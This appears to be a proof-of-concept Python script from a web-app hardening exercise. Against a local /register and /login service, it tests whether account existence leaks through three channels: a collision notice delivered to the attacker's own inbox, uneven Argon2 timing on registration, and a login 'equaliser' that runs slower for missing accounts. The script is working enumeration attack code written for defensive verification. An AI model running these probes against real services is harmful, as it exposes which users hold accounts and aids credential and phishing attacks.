"""
Attack #1b / #3b — ENUMERATION THROUGH SIDE CHANNELS  (CWE-204, CWE-208)
Target: /register and /login on 127.0.0.1:5000

Premise
-------
Fixing enumeration means removing EVERY observable difference, not just the
response text. The first hardening attempt made the bodies identical but left
three other signals:

  A. A username collision sent an "exists" notice to the address in the
     request. The attacker registers username=root with their OWN address and
     reads the answer in their own inbox.
  B. /register ran Argon2 only when the address was new. A new address cost
     ~40 ms, an existing one ~1 ms.
  C. /login's "equaliser" for a missing account did ph.hash() + ph.verify(),
     two Argon2 operations against one for a real account, so a missing
     account answered ~2x SLOWER. The fix widened the gap it meant to close.

What this script proves
-----------------------
It runs A with a control, then measures B and C (median of N requests each),
then reports which channels separate existing from non-existing accounts.
Each channel is judged from the measurements; nothing is assumed.

Runs unmodified against a fresh instance. Timing thresholds are deliberately
loose (1.5x) so ordinary jitter does not count as a finding.
"""

import time
import uuid
import statistics
import requests

BASE = "http://127.0.0.1:5000"
EXISTING = "victim@corp.example"
N = 11            # 2N+2 /register calls stays under the hardened 30/min per-IP cap
PW = "side-channel-probe-password"
RATIO = 1.5


def timed(path, body):
    t0 = time.perf_counter()
    r = requests.post(f"{BASE}{path}", json=body)
    return (time.perf_counter() - t0) * 1000, r


def median_ms(make_body, path):
    return statistics.median(timed(path, make_body())[0] for _ in range(N))


def inbox(addr):
    return (requests.get(f"{BASE}/outbox").json() or {}).get(addr) or {}


def main():
    print("=" * 68)
    print("ATTACK #1b/#3b - Enumeration via timing and the attacker's own inbox")
    print("Target:", BASE)
    print("=" * 68)
    leaks = []

    # A. username collision (first: it needs /register before any rate limit) -> what lands in OUR inbox?
    mine_taken = f"atk_{uuid.uuid4().hex[:8]}@attacker.test"
    mine_free = f"atk_{uuid.uuid4().hex[:8]}@attacker.test"
    requests.post(f"{BASE}/register", json={"username": "root", "email": mine_taken, "password": PW})
    requests.post(f"{BASE}/register", json={"username": f"free_{uuid.uuid4().hex[:8]}",
                                            "email": mine_free, "password": PW})
    k_taken, k_free = inbox(mine_taken).get("kind"), inbox(mine_free).get("kind")
    print(f"\n[A] our inbox  after username 'root': kind={k_taken!r} | "
          f"after a free username: kind={k_free!r}")
    if k_taken != k_free:
        leaks.append("username collision visible in attacker's own inbox")


    # B. register timing
    def fresh():
        u = uuid.uuid4().hex[:10]
        return {"username": f"probe_{u}", "email": f"probe_{u}@probe.test", "password": PW}
    t_new = median_ms(fresh, "/register")
    t_old = median_ms(lambda: {"username": f"probe_{uuid.uuid4().hex[:10]}",
                               "email": EXISTING, "password": PW}, "/register")
    r = max(t_new, t_old) / max(min(t_new, t_old), 0.01)
    print(f"[B] /register  new address {t_new:6.1f} ms | existing address {t_old:6.1f} ms "
          f"-> {r:.1f}x")
    if r > RATIO:
        leaks.append(f"register timing ({r:.1f}x)")

    # C. login timing
    t_real = median_ms(lambda: {"email": EXISTING, "password": "wrong-password-xyz"}, "/login")
    t_miss = median_ms(lambda: {"email": f"ghost_{uuid.uuid4().hex[:8]}@probe.test",
                                "password": "wrong-password-xyz"}, "/login")
    r = max(t_real, t_miss) / max(min(t_real, t_miss), 0.01)
    print(f"[C] /login     existing acct {t_real:6.1f} ms | missing acct     {t_miss:6.1f} ms "
          f"-> {r:.1f}x")
    if r > RATIO:
        leaks.append(f"login timing ({r:.1f}x)")

    print("\n" + "-" * 68)
    if leaks:
        print("[+] ATTACKER GAIN - identical response bodies, but account existence")
        print("    still leaks through:")
        for l in leaks:
            print(f"      - {l}")
        print("    (CWE-208 observable timing discrepancy, CWE-204)")
    else:
        print("[-] No side channel separated existing from missing accounts on this run.")
    print("-" * 68)


if __name__ == "__main__":
    main()
